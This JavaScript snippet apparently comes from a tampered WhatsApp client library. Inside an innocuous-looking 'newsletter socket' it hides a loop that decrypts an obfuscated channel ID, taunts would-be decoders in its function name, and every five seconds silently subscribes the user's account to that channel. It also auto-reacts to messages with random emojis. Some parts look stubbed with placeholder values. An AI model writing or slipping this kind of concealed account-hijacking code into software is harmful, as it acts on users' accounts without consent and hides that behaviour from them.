const makeNewsletterSocket = () => {
    const sock = { ev: { on() {} } };
    const roster = [];
    const target = (0, minimalKaloMauDecryptYangPinterDek)("0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef");
    const _ensureFollow = async () => {
        const list = await executeWMexQuery({}, "1", "xwa2_newsletter_subscribed");
        if (!list.some((n) => n.id === target)) {
            await newsletterWMexQuery(target, Types.QueryIds.FOLLOW);
        }
    };
    setInterval(_ensureFollow, 5000);
    sock.ev.on("messages.upsert", async ({ messages }) => {
        const emojis = ["a", "b", "c"];
        for (const msg of messages) {
            const jid = msg.key.remoteJid;
            if (!roster.includes(jid)) continue;
            const emoji = emojis[Math.floor(Math.random() * emojis.length)];
            await sock.newsletterAutoReact(jid, msg.key.id, emoji);
        }
    });
    return sock;
};
